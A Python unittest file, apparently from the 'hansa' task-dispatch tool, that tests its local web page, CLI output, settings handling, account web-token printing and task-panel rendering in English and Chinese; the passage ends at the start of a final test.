"""The tests of the page (hansa web, its tabs, header, languages, settings and messages), moved out of tests/test_hansa.py's DeskTest."""
import concurrent.futures
import contextlib
import copy
import csv
import gzip
import http.client
import inspect
import io
import json
import os
import re
import shutil
import signal
import socket
import stat
import subprocess
import sys
import tempfile
import threading
import time
import types
import unittest
import unittest.mock
import urllib.error
import urllib.request
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))

import tests.git_env as git_env  # noqa: E402 - as hansa is imported: every git in a test reads it
git_env.apply()

from hansa import alert, cli, cost, disk, memory, notify, plugin, prices, up, views, web  # noqa: E402
from hansa.cli import main  # noqa: E402
from hansa.desk import Desk, account_web_token, account_web_token_file, now, public_settings, validate, write_json  # noqa: E402
from hansa.run import Dispatcher, provider_problem  # noqa: E402
from hansa.web import start_web  # noqa: E402
from hansa.web import _save_settings as save_from_page  # noqa: E402
from tests.kit import setUpModule, skip_in_sandbox, skip_unless_ports, unix_sockets_refused, NEED_UNIX_SOCKETS  # noqa: E402,F401 - setUpModule: unittest runs it for this module's tests
from tests.desk_case import DeskCase  # noqa: E402


class PageTest(DeskCase):
    def test_show_report_export_and_page_keep_the_original_report_text(self):
        tid = self.desk.new_task("Worker output", state="done", lane="a",
                                 denials=["Bash: make"], denial_reasons=["\x1b[0m"])
        raw = "report\x07\r\n\t第二行🙂\u202e"
        (self.desk.tasks_dir / tid / "result.md").write_bytes(raw.encode("utf-8"))
        self.assertEqual(self.hansa("show", tid, "--report"), raw.replace("\r\n", "\n") + "\n")
        shown = views.task_page(self.desk, tid)["text"]
        self.assertIn("  report\x07\n  \t第二行🙂\u202e", shown)
        self.assertIn("Claude Code said: \n", shown)

    def test_show_page_retry_and_verify_replace_invalid_utf8_in_reports(self):
        base = self.git_out("rev-parse", "HEAD")
        head = self.commit_in_repo("hello.txt", "hello\n")
        tid = self.desk.new_task("Add hello.txt", state="done", lane="a", base=base, head=head, commits=1)
        self.git_out("branch", f"task/{tid}", head)
        folder = self.desk.tasks_dir / tid
        self.assertNotIn("\nreport:\n", self.hansa("show", tid))
        self.assertEqual(self.hansa("show", tid, "--report"), f"(no report: {tid} is done)\n")
        self.assertNotIn("\nreport:\n", views.task_page(self.desk, tid)["text"])

        (folder / "result.md").write_bytes(b"report \xff end\n")
        with self.subTest(reader="show"):
            self.assertIn("\nreport:\n  report � end\n", self.hansa("show", tid))
        with self.subTest(reader="show --report"):
            self.assertEqual(self.hansa("show", tid, "--report"), "report � end\n")
        with self.subTest(reader="task page"):
            self.assertIn("\nreport:\n  report � end\n", views.task_page(self.desk, tid)["text"] + "\n")

        quote = r"(?m)^BEGIN REPORT ([0-9a-f]{16})\nreport � end\nEND REPORT \1$"
        with self.subTest(reader="verify"):
            self.hansa("verify", tid)
            vid = self.desk.meta(tid)["verify"]
            self.assertEqual(self.desk.meta(vid)["state"], "queued")
            verification = self.desk.tasks_dir / vid
            self.assertRegex((verification / "task.md").read_text(encoding="utf-8"), quote)
            self.desk.update(vid, state="done", verdict="holds")
            (verification / "result.md").write_bytes(b"verification \xff end\n")
        with self.subTest(reader="retry"):
            self.hansa("retry", tid, "x")
            retry = self.desk.meta(tid)["replaced_by"]
            self.assertEqual(self.desk.meta(retry)["state"], "queued")
            task = (self.desk.tasks_dir / retry / "task.md").read_text(encoding="utf-8")
            self.assertRegex(task, quote)
            self.assertRegex(task, quote.replace("report � end", "verification � end"))

    # -- the page's route to one kept picture (web.py, /api/picture; pictures.kept_bytes) --------------------------
    def test_retired_settings_are_ignored_on_load_validate_run_and_page_save(self):
        old = self.desk.settings()
        retired = {"design": ["bad model"], "browser": 12, "coordinator_read": "missing",
                   "audits_cost": "yes"}
        old.update(retired)
        old["coordinator"]["audits_cost"] = "not a boolean"
        old["providers"]["claude"]["rest_minutes"] = "not a number"
        old["lanes"]["a"].update(preview=["missing"], preview_wait_s=-2, note={"old": "note"})
        write_json(self.desk.settings_path, old)
        self.assertEqual(validate(old, self.desk.root), [])
        public = public_settings(self.desk)
        self.assertEqual(public["problems"], [])
        current = public["settings"]
        self.assertFalse(set(retired) & set(current))
        self.assertNotIn("audits_cost", current["coordinator"])
        self.assertNotIn("rest_minutes", current["providers"]["claude"])
        self.assertFalse({"preview", "preview_wait_s", "note"} & set(current["lanes"]["a"]))
        for words in (("status",), ("explain",), ("explain", "lane", "a"), ("explain", "provider", "claude")):
            text = self.hansa(*words)
            for key in retired:
                self.assertNotIn(key, text)
        tid = self.desk.new_task("Add hello.txt", lane="a", browser=True)
        self.assertEqual(self.settle(Dispatcher(self.desk), tid)["state"], "done")
        self.assertEqual(self.desk.save_settings(old, by="page"), [])
        saved = json.loads(self.desk.settings_path.read_text())
        self.assertNotIn("alert_bark", saved)
        self.assertNotIn("alert_bark", current)
        self.assertEqual(saved, current)

    def test_go_test_lifts_a_test_files_build_error_under_its_pkg_test_header(self):
        passing = "".join(f"=== RUN   TestP{i}\n--- PASS: TestP{i} (0.00s)\n" for i in range(10))
        shown = self.failing_show(
            "# example.com/m/c [example.com/m/c.test]\nc/c_test.go:5:2: undefined: NewThing\n"
            "c/c_test.go:9:14: cannot use 3 (untyped int constant) as string value in argument to Parse\n"
            "FAIL\texample.com/m/c [build failed]\n" + passing + "PASS\nok  \texample.com/m/d\t0.002s\n"
            "?   \texample.com/m/e\t[no test files]\nFAIL\n")
        self.assertIn("  the errors, from its output:\n    # example.com/m/c [example.com/m/c.test]\n"
                      "    c/c_test.go:5:2: undefined: NewThing\n    c/c_test.go:9:14: cannot use 3 (untyped int "
                      "constant) as string value in argument to Parse\n  its last lines:\n", shown)
        shown = self.failing_show(  # go vet's header, as before
            "# example.com/m/c\n# [example.com/m/c]\nc/c.go:7:2: fmt.Printf format %d has arg s of wrong type string\n"
            + passing + "FAIL\n")
        self.assertIn("    # [example.com/m/c]\n    c/c.go:7:2: fmt.Printf format %d", shown)

    def test_task_page_uses_the_same_escaped_file_names_as_show(self):
        tid = self.desk.new_task("Add a file", state="done", lane="a", files=["a\nnext: X", "b\x1b[2K.txt"], commits=1)
        page = views.task_page(self.desk, tid)
        self.assertEqual(page["text"] + "\n", self.hansa("show", tid, "--full"))
        self.assertIn(r"  a\nnext: X", page["text_parts"])
        self.assertIn(r"  b\x1b[2K.txt", page["text_parts"])

    def test_status_and_explain_say_where_the_web_page_is(self):
        st = views.status(self.desk)
        self.assertEqual(st["page"], {"host": "127.0.0.1", "port": 8765, "up": False, "stuck": False, "answers": True,
                                      "served": False, "held": None})
        says = ("web page: not served now, since hansa serve is not running; it serves it at http://127.0.0.1:8765/ "
                "(the default)")
        self.assertIn(says, views.status_text(st))
        lines = views.status_text({**st, "serve_code": "hansa serve runs old code: restart it",
                                   "alert_failed": "the alert command failed"}).splitlines()
        self.assertEqual(lines[1:4], ["hansa serve runs old code: restart it", "the alert command failed", says])
        self.assertIn(says, self.hansa_out("explain", "server"))
        self.assertNotIn("http://", self.hansa_out("explain"))  # explain alone does not repeat it
        (self.desk.state_dir / "web-port").write_text("9001")
        (self.desk.state_dir / "web-host").write_text("0.0.0.0")
        with unittest.mock.patch("hansa.views.server_state", return_value={"state": "up", "pid": 1, "quiet": 0,
                                                                            "answers": True}):
            self.assertIn("web page: http://127.0.0.1:9001/ (it listens on every address), served now by hansa serve",
                          self.hansa_out("explain", "server"))  # an address one can open, not 0.0.0.0
        self.assertIn("it serves it at http://127.0.0.1:9001/ (it listens on every address) (where it last did)",
                      self.hansa_out("explain", "server"))
        # a server whose rounds are stuck: its page answers while its process does, and not when that is stopped
        stuck = {"state": "stuck", "pid": 1, "quiet": 900, "answers": True}
        with unittest.mock.patch("hansa.views.server_state", return_value=stuck):
            self.assertIn("served now by hansa serve, though its rounds are stuck", self.hansa_out("explain", "server"))
        with unittest.mock.patch("hansa.views.server_state", return_value={**stuck, "answers": False}):
            said = self.hansa_out("explain", "server")
        self.assertIn("web page: http://127.0.0.1:9001/ (it listens on every address), but hansa serve is not "
                      "answering now", said)
        self.assertNotIn("served now", said)

    def test_page_marks_legacy_dangling_exception_and_names_save_refusal(self):
        settings = {**self.desk.settings(), "release_forbidden": ["kept"],
                    "release_forbidden_except": [{"entry": "private-orphan", "lanes": ["a", "b"]}]}
        reason = "release_forbidden_except: exception 1 (lanes a, b) names no entry in release_forbidden"
        for language in ("en", "zh"):
            with self.subTest(language=language):
                shown = self.forbidden_exception_page("exception-dangling", settings, language)
                self.assertIn(reason if language == "en" else "第 1 条豁免（工作线 a、b）", shown["warning"])
                self.assertIn("private-orphan", shown["row"])
                self.assertTrue(shown["unavailable"])
                self.assertIn(reason, shown["refused"])
                self.assertEqual(save_from_page(self.desk, shown["firstPost"]),
                                 {"ok": False, "problems": [reason], "problem_details": [{"code": "field_rule", "values": {
                                     "field": "release_forbidden_except", "reason": "exception_missing", "entry": 1, "lanes": ["a", "b"]}}]})
                self.assertEqual(shown["posted"]["settings"]["release_forbidden_except"], [])
                self.assertTrue(save_from_page(self.desk, shown["posted"])["ok"])

    @unittest.skipUnless(shutil.which("node"), "needs node to render the page")
    def test_merge_batch_page_names_companions_and_check_owner_in_both_languages(self):
        d, tasks, gates, runs, blocker = self.batch_queue()
        harness = self.tmp / "page.js"
        harness.write_text(self.PAGE_HARNESS)
        page = Path(__file__).resolve().parent.parent / "hansa" / "ui.html"
        for language, words in (("en", "Checked with"), ("zh", "一起检查")):
            r = subprocess.run(["node", str(harness), str(page), "status", language],
                               input=json.dumps({"/api/status": views.status(self.desk)}),
                               capture_output=True, text=True, timeout=60)
            self.assertEqual(r.returncode, 0, r.stderr)
            self.assertIn(words, json.loads(r.stdout))
            self.assertIn(tasks[0], json.loads(r.stdout))
        self.batch_finish(d, tasks, gates)

    @unittest.skipUnless(shutil.which("node"), "needs node to run the page's script")
    def test_merge_lane_page_uses_execution_lane_and_shows_what_it_serves(self):
        from hansa import web
        _, tid = self.merge_lane_task()
        self.hansa("merge", tid)
        st = views.status(self.desk)
        self.assertEqual(st["merging"][0]["lane"], "m")
        [lane] = [l for l in st["lanes"] if l["name"] == "m"]
        self.assertEqual((lane["merge_lane"], lane["merge_for"]), (True, ["a"]))
        harness = self.tmp / "page.js"
        harness.write_text(self.PAGE_HARNESS.replace("console.log(JSON.stringify(nulls));",
                           "console.log(JSON.stringify({nulls, text: ids['#tab-status'].textContent}));"))
        for waiting, text in (("", "merge lane for lanes a; takes no work"),
                              ("slot", "merge check queued: waits for a free concurrency slot"),
                              ("try", "merge check queued: waits for lane m, held by a try")):
            st["merging"][0]["waiting_for"] = waiting
            given = {"/api/settings": public_settings(self.desk), "/api/status": st, "/api/events": []}
            r = subprocess.run(["node", str(harness), str(web.UI), "nulls"], input=json.dumps(given),
                               capture_output=True, text=True, timeout=60)
            self.assertEqual(r.returncode, 0, r.stderr)
            rendered = json.loads(r.stdout)
            self.assertEqual(rendered["nulls"], [])
            self.assertIn(text, rendered["text"])

    def test_the_web_command_opens_the_port_this_desks_server_serves_on(self):
        skip_unless_ports(self)
        env = {k: v for k, v in os.environ.items() if k not in ("HANSA_ROLE", "HANSA_TASK")}
        bin_ = str(Path(__file__).resolve().parent.parent / "bin" / "hansa")
        (self.tmp / "t").mkdir()  # where the server tries srt when it starts: in the test's folder, gone with it
        serve = subprocess.Popen([bin_, "--desk", str(self.desk.root), "serve", "--port", "0"],
                                 stdout=subprocess.PIPE, stderr=subprocess.DEVNULL, text=True,
                                 env={**env, "TMPDIR": str(self.tmp / "t")})

        def stop():  # as Ctrl+C does: a server stopped while it tries srt removes the folder it tried it in
            if serve.poll() is None:
                serve.send_signal(signal.SIGINT)
                try:
                    serve.wait(20)
                except subprocess.TimeoutExpired:
                    serve.kill()
                    serve.wait()
        self.addCleanup(stop)
        self.addCleanup(serve.stdout.close)
        said = serve.stdout.readline()
        port = int(re.search(r"web page on 127\.0\.0\.1:(\d+) ", said).group(1))
        self.assertNotEqual(port, 0)
        self.assertEqual((self.desk.state_dir / "web-port").read_text(), str(port))
        r = subprocess.run([bin_, "--desk", str(self.desk.root), "web"], input="", capture_output=True, text=True,
                           env=env, timeout=20)
        self.assertEqual((r.returncode, r.stderr), (0, ""))
        address, keep_open = r.stdout.splitlines()
        account_key = account_web_token_file().read_text()
        self.assertTrue(address == f"Open http://127.0.0.1:{port}/#t={account_key}")
        self.assertIn("Keep this window open", keep_open)
        with urllib.request.urlopen(address.partition(" ")[2], timeout=10) as page:  # the page of this desk
            self.assertEqual(page.status, 200)
        request = urllib.request.Request(f"http://127.0.0.1:{port}/api/desks",
                                         headers={"Authorization": "Bearer " + address.split("#t=", 1)[1]})
        with urllib.request.urlopen(request, timeout=10) as desks:
            self.assertEqual(desks.status, 200)
            self.assertTrue(json.load(desks)["account"])
        r = subprocess.run([bin_, "--desk", str(self.desk.root), "web", "--port", "9999"], input="",
                           capture_output=True, text=True, env=env, timeout=20)
        self.assertTrue(r.stdout.splitlines()[0] == f"Open http://127.0.0.1:9999/#t={account_key}")
        stop()
        self.assertEqual(os.listdir(self.tmp / "t"), [])

    def printed_web(self, *args):
        err = io.StringIO()
        with unittest.mock.patch.object(cli.os, "read", return_value=b""), contextlib.redirect_stderr(err):
            return self.hansa("web", *args).splitlines(), err.getvalue().splitlines()

    def test_web_creates_and_prints_the_account_key_when_the_server_is_stopped(self):
        path = account_web_token_file()
        self.assertFalse(path.exists())
        lines, errors = self.printed_web()
        self.assertTrue(path.exists())
        self.assertEqual(stat.S_IMODE(path.stat().st_mode), 0o600)
        self.assertEqual(errors, [])
        address, stopped, keep_open = lines
        self.assertTrue(address == f"Open http://127.0.0.1:8765/#t={path.read_text()}")
        self.assertIn("hansa serve is not running", stopped)
        self.assertIn(" up", stopped)
        self.assertIn("Keep this window open", keep_open)

    def test_web_reports_an_unusable_account_key_and_prints_the_desks_key(self):
        path = account_web_token_file()
        path.parent.mkdir(parents=True, exist_ok=True)
        target = self.tmp / "linked-key"
        target.write_text("v2_" + "A" * 43)
        path.symlink_to(target)
        with contextlib.redirect_stderr(io.StringIO()) as serve:
            self.assertIsNone(account_web_token())
        lines, errors = self.printed_web("--port", "9999")
        (warning,) = errors
        self.assertIn("not a regular file", warning)
        self.assertEqual(warning, serve.getvalue().strip().replace("hansa serve:", "hansa web:", 1))
        address, stopped, keep_open = lines
        self.assertTrue(address == f"Open http://127.0.0.1:9999/#t={self.desk.web_token()}")
        self.assertIn("hansa serve is not running", stopped)
        self.assertIn("Keep this window open", keep_open)
        self.assertTrue(path.is_symlink())

    def test_web_reports_an_older_running_server_and_prints_the_desks_key(self):
        account_web_token()
        running = {"state": "up", "pid": 123}
        (self.desk.state_dir / "web-port").write_text("9876")
        for code in ({"pid": 123}, {"pid": 122, "page_prefix_version": 1}):
            with self.subTest(code=code), unittest.mock.patch.object(cli, "server_state", return_value=running):
                write_json(self.desk.state_dir / "serve-code", code)
                lines, errors = self.printed_web()
                self.assertEqual(errors, [])
                address, older, keep_open = lines
                self.assertTrue(address == f"Open http://127.0.0.1:9876/#t={self.desk.web_token()}")
                self.assertIn("older hansa", older)
                self.assertIn("only its own page key", older)
                self.assertIn("hansa up", older)
                self.assertIn("one address for all the account's desks", older)
                self.assertIn("Keep this window open", keep_open)

    def test_web_mentions_the_header_only_when_the_account_lists_multiple_desks(self):
        account_key = account_web_token()
        self.assertEqual(up.list_desk(self.desk), "")
        self.assertEqual(up.list_desk(cli.init_desk(self.tmp / "second")), "")
        lines, errors = self.printed_web()
        self.assertEqual(errors, [])
        address, header, stopped, keep_open = lines
        self.assertTrue(address == f"Open http://127.0.0.1:8765/#t={account_key}")
        self.assertIn("page's header lists the other desks", header)
        self.assertIn("hansa serve is not running", stopped)
        self.assertIn("Keep this window open", keep_open)

    def test_web_uses_the_running_servers_account_key_and_list_with_a_different_state_home(self):
        server_env = {"XDG_STATE_HOME": str(self.tmp / "server-state")}
        with unittest.mock.patch.dict(os.environ, server_env):
            account_key = account_web_token()
            self.assertEqual(up.list_desk(self.desk), "")
            self.assertEqual(up.list_desk(cli.init_desk(self.tmp / "second")), "")
        write_json(self.desk.state_dir / "serve-start.json", {"env": server_env})
        write_json(self.desk.state_dir / "serve-code", {"pid": 123, "page_prefix_version": 1})
        with unittest.mock.patch.object(cli, "server_state", return_value={"state": "up", "pid": 123}):
            lines, errors = self.printed_web()
        address, header, keep_open = lines
        self.assertTrue(address == f"Open http://127.0.0.1:8765/#t={account_key}")
        self.assertIn("page's header lists the other desks", header)
        self.assertIn("Keep this window open", keep_open)
        self.assertEqual(errors, [])
        self.assertFalse(account_web_token_file().exists())

    def test_the_web_command_ends_when_its_connection_does(self):
        # run over ssh to keep a tunnel to the page open; a closed window or a laptop gone to sleep
        # must not leave it running on the server
        env = {k: v for k, v in os.environ.items() if k not in ("HANSA_ROLE", "HANSA_TASK")}
        p = subprocess.Popen([str(Path(__file__).resolve().parent.parent / "bin" / "hansa"), "--desk", str(self.desk.root),
                              "web"], stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, env=env)
        self.addCleanup(lambda: p.poll() is None and p.kill())
        self.addCleanup(p.stdout.close)
        self.assertIn("/#t=", p.stdout.readline().decode())
        p.stdin.close()  # what sshd does when the connection closes
        try:
            code = p.wait(timeout=5)
        except subprocess.TimeoutExpired:
            self.fail("hansa web kept running after its connection closed")
        self.assertEqual(code, 0)

    # -- a Claude Code session's identity stays out of what hansa starts (hansa/__init__.py) -------------------
    def test_cancelled_merge_check_keeps_alphas_review_result_notices_show_status_wait_and_page(self):
        # Row 15: the page consumes views.status; no server or local port is needed.
        from hansa import run
        with self.oom_counter() as vmstat:
            d, desk, tid, root = self.oom_check_task("cancel-review", "wait", vmstat, True)
            try:
                self.soon(lambda: (d.tick(), (root / "ready").exists())[1])
                proc = d.merge_procs[tid]
                with unittest.mock.patch.object(cli, "stop", side_effect=lambda *a: (os.killpg(proc.pid, signal.SIGKILL), proc.wait(timeout=10))), \
                        contextlib.redirect_stdout(io.StringIO()):
                    main(["--desk", str(desk.root), "cancel", tid])
                m = self.oom_settle(d, desk, tid)
                self.assertEqual((m["state"], m["merge_check"], m["merge_check_result"]), ("done", None, None))
                events = [json.loads(x) for x in desk.events_path.read_text().splitlines()]
                ended = [e for e in events if e.get("event") == "merge_check_ended"]
                self.assertEqual(ended[-1]["note"], "cancelled")
                self.assertIsNone(notify._item(desk, ended[-1]))
                self.assertIn("hansa diff", notify._next_step(desk, tid))
                self.assertNotIn("--update", notify._next_step(desk, tid))
                self.assertNotIn("merge check", views.show_text(desk, tid))
                self.assertNotIn("merge check FAILED", views.status_text(views.status(desk)))
                review = next(x for x in views.status(desk)["review"] if x["id"] == tid)
                self.assertIsNone(review["merge_check"])
                output = io.StringIO()
                with contextlib.redirect_stdout(output):
                    main(["--desk", str(desk.root), "wait", tid, "--timeout", "0"])
                self.assertIn(f"{tid} done", output.getvalue())
                self.assertNotIn("merge check did not pass", output.getvalue())
            finally:
                for proc in d.merge_procs.values():
                    run.stop(proc.pid, proc=proc)

    def test_the_page_routes_the_top_up_control(self):
        why = unix_sockets_refused()
        if why:
            skip_in_sandbox(self, why, *NEED_UNIX_SOCKETS)
        self.credit_run()
        self.assertEqual(self.page_post("/api/provider/top-up", {"provider": "claude"}), {"ok": True})
        self.assertEqual(provider_problem(self.desk, self.desk.settings(), "claude"), "")

    # -- hansa posts to a coordinator's session (hansa/notify.py) ------------------------------------------
    def test_todos_keep_300_closed_items_and_page_filter_to_the_oldest(self):
        from hansa import disk
        history = [{"id": n, "text": f"To-do {n}", "created": n, "closed": n + 1,
                    "answer": "Old page answer"} for n in range(1, 301)]
        write_json(self.desk.asks_path, history)
        self.hansa_out("ask", "New item")
        self.assertEqual(views.todo_list(self.desk, state="open")["total"], 1)
        self.hansa_out("ask", "--close", "301", "Principal finished it")
        before = self.desk.asks_path.read_bytes()
        disk.trim(self.desk)
        self.assertEqual(self.desk.asks_path.read_bytes(), before)
        self.assertEqual(len(self.desk.asks()), 301)
        ids = []
        for page in range(1, 8):
            rep = views.todo_list(self.desk, page=page, state="closed")
            self.assertEqual((rep["page"], rep["pages"], rep["total"]), (page, 7, 301))
            self.assertEqual(len(rep["rows"]), 50 if page < 7 else 1)
            ids.extend(a["id"] for a in rep["rows"])
        self.assertEqual(ids, list(range(301, 0, -1)))
        self.assertEqual(views.todo_list(self.desk, page=999)["page"], 7)
        self.assertEqual(views.todo_list(self.desk, page=-1)["page"], 1)
        self.assertEqual(views.todo_list(self.desk, state="open"),
                         {"rows": [], "page": 1, "pages": 1, "total": 0})
        self.assertEqual(views.todo_list(self.desk, page=7)["rows"][0]["answer"], "Old page answer")

    def test_todos_page_read_only_translated_plain_text_and_paginated(self):
        if not shutil.which("node"):
            self.skipTest("needs node to run the page's script")
        harness = self.tmp / "todos-page.js"
        harness.write_text(self.PAGE_HARNESS)
        page = Path(__file__).resolve().parent.parent / "hansa" / "ui.html"
        rows = [{"id": n, "text": "<b>x</b>", "why": "<i>only you</i>", "holds": True,
                 "created": 1700000000, "closed": 1700000010, "reason": "<em>done</em>"}
                for n in range(51, 1, -1)]
        for language in ("en", "zh"):
            replies = {"/api/todos": {"rows": rows, "page": 1, "pages": 2, "total": 51}}
            result = subprocess.run(["node", str(harness), str(page), "todos", language],
                                    input=json.dumps(replies), capture_output=True, text=True, timeout=60)
            self.assertEqual(result.returncode, 0, result.stderr)
            self.assertEqual(json.loads(result.stdout), {"ok": True})

    # -- the page's one task panel (hansa/ui.html: taskLink, openTask) ------------------------------------------------

    def task_panel_page(self, language):
        if not shutil.which("node"):
            self.skipTest("needs node to run the page's script")
        status = views.status(self.desk)
        status["queued"] = [{"id": "t0042", "lane": "a", "title": "Long report task", "waiting": "paused"}]
        status["review"] = [{"id": "t0043", "lane": "a", "title": "Review task", "check": True}]
        said = "Look at t0042's pictures, 任务t0043，then t0050.1\nat0042 and t0042x stay text; t9999 is linked"
        status["asks"] = [{"id": 3, "text": said, "holds": False, "created": 1700000000}]
        at = {"created": 1700000000, "started": 1700000060, "finished": 1700000600}
        report = "Summary line\n\n| a | b |\n|---|---|\n| 1 | 2 |\nAfter table\n```\ncode line\n```\nEnd"
        replies = {
            "/api/status": status, "/api/events": [],
            "/api/task?id=t0042": {"meta": {"id": "t0042", "title": "Long report task", "state": "done", "lane": "a",
                                            "provider": "example", "verify": "t0050", "parent": "t0041", **at,
                                            "pictures": [{"name": "a.png"}, {"name": "b.png"}]}, "text": report},
            "/api/task?id=t0050": {"meta": {"id": "t0050", "kind": "verify", "parent": "t0042", "state": "done",
                                            "title": "Verify the long report task", "verdict": "holds", **at},
                                   "text": "Verification report"},
            "/api/task?id=t0041": {"meta": {"id": "t0041", "title": "Earlier try", "state": "replaced", "parent": "t0040"},
                                   "text": "Earlier report"},
            "/api/task?id=t0040": {"meta": {"id": "t0040", "title": "First try", "state": "failed"}, "text": "First report"},
            "/api/task?id=t0043": {"meta": {"id": "t0043", "title": "Review task", "state": "done"}, "text": "Review report"},
            "/api/todos": {"rows": [{"id": 3, "text": said, "why": "", "holds": False, "created": 1700000000,
                                     "reason": "Done in t0041"}], "page": 1, "pages": 1, "total": 1},
            "notFound": ["/api/task?id=t9999"],
            "pictures": {"t0042/0": "image/png", "t0042/1": "image/png"},
        }
        harness = self.tmp / "task-panel-page.js"
        harness.write_text(self.PAGE_HARNESS)
        page = Path(__file__).resolve().parent.parent / "hansa" / "ui.html"
        result = subprocess.run(["node", str(harness), str(page), "task-panel", language],
                                input=json.dumps(replies), capture_output=True, text=True, timeout=60)
        self.assertEqual(result.returncode, 0, result.stderr)
        return json.loads(result.stdout), said

    def test_task_panel_opens_a_task_beside_the_page_and_keeps_the_table_as_it_is(self):
        for language in ("en", "zh"):
            with self.subTest(language=language):
                out, _ = self.task_panel_page(language)
                en = language == "en"
                self.assertTrue(out["inPage"], "one panel for the page, outside the tabs")
                self.assertEqual(out["attrs"], {"role": "dialog", "modal": "false", "labelledby": "task-panel-title",
                                                "hidden": True})
                self.assertEqual(out["opener"], {"haspopup": "dialog", "controls": "task-panel", "expanded": None})
                self.assertEqual(out["opened"], {"open": True, "title": "t0042 · Long report task",
                                                 "state": "Awaiting review" if en else "做完待审", "path": ["t0042"],
                                                 "back": [], "close": "Close" if en else "关闭", "focus": "title"})
                self.assertTrue(out["unchanged"], "the table's cell and the tab stay as they were")
                self.assertEqual(out["first"], "ol", "the steps first")
                # prose wraps; a table and a fenced code block keep their lines in blocks that scroll sideways
                self.assertEqual([(b["wide"], b["text"]) for b in out["blocks"]], [
                    (False, "Summary line\n"), (True, "| a | b |\n|---|---|\n| 1 | 2 |"), (False, "After table"),
                    (True, "```\ncode line\n```"), (False, "End")])
                self.assertEqual(out["gone"], {"detailOpen": "undefined", "boxes": 0})
                css = out["css"]
                self.assertRegex(css, r"\.task-panel-head \{[^}]*flex:none")
                self.assertRegex(css, r"\.task-panel-body \{[^}]*flex:1; min-height:0; overflow-x:hidden; overflow-y:auto")

    def test_task_panel_shows_a_related_task_in_place_with_the_way_back(self):
        for language in ("en", "zh"):
            with self.subTest(language=language):
                out, _ = self.task_panel_page(language)
                back = "← t0042 · Long report task"
                self.assertEqual([(x["title"], x["path"], x["back"]) for x in out["related"]], [
                    ("t0050 · Verify the long report task", ["t0042", "t0050"], [back]),
                    ("t0042 · Long report task", ["t0042"], []),  # on the path: a way back, not opened again
                    ("t0041 · Earlier try", ["t0042", "t0041"], [back]),
                    ("t0040 · First try", ["t0042", "t0041", "t0040"], [back, "← t0041 · Earlier try"]),
                    ("t0041 · Earlier try", ["t0042", "t0041"], [back]),
                    ("t0042 · Long report task", ["t0042"], [])])
                self.assertTrue(all(x["open"] and x["focus"] == "title" for x in out["related"]))
                self.assertEqual(out["backTitle"], "Back to t0042" if language == "en" else "返回 t0042",
                                 "a task already on the path is offered as the way back")
                # another id on the page: that task, and the path starts again
                self.assertEqual((out["other"]["title"], out["other"]["path"], out["other"]["back"]),
                                 ("t0043 · Review task", ["t0043"], []))
                self.assertEqual(out["escape"], {"open": False, "focus": True, "emptied": True})
                self.assertEqual(out["otherTab"], {"open": False})

    def test_task_panel_keeps_its_place_across_the_status_refresh_and_gives_the_focus_back(self):
        for language in ("en", "zh"):
            with self.subTest(language=language):
                out, _ = self.task_panel_page(language)
                self.assertEqual(out["sameRefresh"], {"read": True, "kept": True, "open": True, "focus": "t0050"},
                                 "the same answer changes nothing in the panel")
                self.assertEqual(out["newRefresh"], {"redrawn": True, "text": True, "top": 120, "left": 80,
                                                     "focus": "t0050", "focusInPanel": True, "path": ["t0042"]})
                self.assertEqual(out["pictureRefresh"], {"viewOpen": True, "thumbRedrawn": True, "panelOpen": True,
                                                         "focus": "t0042/1", "focusInPanel": True})
                self.assertTrue(out["openerRedrawn"])
                self.assertEqual(out["close"], {"open": False, "focus": True}, "Close gives the focus to the redrawn id")

    def test_task_panel_says_when_a_task_is_not_there_or_could_not_be_read(self):
        for language in ("en", "zh"):
            with self.subTest(language=language):
                out, _ = self.task_panel_page(language)
                en = language == "en"
                self.assertEqual((out["missing"]["open"], out["missing"]["close"], out["missing"]["title"]), (True, True, "t9999"))
                self.assertEqual(out["missing"]["alert"], "There is no task t9999" if en else "没有任务 t9999")
                self.assertIn(("The task could not be loaded" if en else "无法加载任务") + ": example server failure",
                              out["failed"]["text"])
                self.assertEqual(out["failed"]["buttons"], ["Retry" if en else "重试"])

    def test_task_ids_in_a_todo_are_links_to_the_task_panel(self):
        for language in ("en", "zh"):
            with self.subTest(language=language):
                out, said = self.task_panel_page(language)
                first, rest = said.split("\n")
                # t and four or more digits, as Desk.add makes ids; against Chinese or punctuation still a link; a
                # verification note's t0050.1 links t0050; inside a longer word (at0042, t0042x) text
                self.assertEqual(out["asks"], {"links": ["t0042", "t0043", "t0050", "t9999"], "text": first, "rest": rest})
                self.assertEqual(out["todos"]["text"], said)
                self.assertEqual(out["todos"]["textLinks"], ["t0042", "t0043", "t0050", "t9999"])
                self.assertEqual((out["todos"]["outcome"], out["todos"]["outcomeLinks"]), ("Done in t0041", ["t0041"]))
                self.assertTrue(out["todos"]["markup"])
                self.assertEqual((out["todoOpens"]["open"], out["todoOpens"]["path"]), (True, ["t0042"]))

    # -- the coordinator's mod (hansa/plugin.py, hansa/mod/) ------------------------------------------------------

    def test_the_start_records_what_was_passed_even_when_the_page_saves_meanwhile(self):
        # the page saves while the start asks Claude Code its version: the start passes and records the window it
        # read first, and the page's save stands, whole, in the file the mod reads
        changed = {"idle_at": 300000, "working_at": 700000}
        probe = plugin.version

        def saving(claude):
            self.assertEqual(self.page_save(lambda s: s.update(coordinator_compact=changed)), self.saved("start", "current"))
            return probe(claude)
        with unittest.mock.patch.object(plugin, "version", saving):
            argv, env, _ = self.start_with_mod()
        self.assertEqual(argv[argv.index("--autocompact") + 1], "550000")
        self.assertEqual(self.mod_record()["autocompact_options"], ["--autocompact", "550000"])
        self.assertEqual(json.loads(Path(env["HANSA_MOD_SETTINGS"]).read_text())["coordinator_compact"], changed)
        self.assertIn(self.MOD_LOADED, self.mod_line())

    # -- a Linux server: the desk belongs to an account, the coordinator is root ---------------------
    # Tests cannot run as root, so the lookups that decide it are replaced: hansa "runs as root" on
    # "Linux", and the desk's owner is the test's own user, which stands for the account.

    def test_page_check_reports_invalid_hansa_claude_as_a_failed_check(self):
        for given, words in self.invalid_claude_overrides():
            with self.subTest(given=given):
                why = self.claude_refusal(given, words)
                reply = self.page_post("/api/check", {"provider": "claude"})
                self.assertFalse(reply["ok"])
                self.assertEqual(reply["detail"], why)
                self.assertEqual(self.desk.provider_state()["claude"]["check"], reply)

    def test_a_lanes_allow_list_holds_web_tools_to_listed_sites(self):
        s = self.desk.settings()
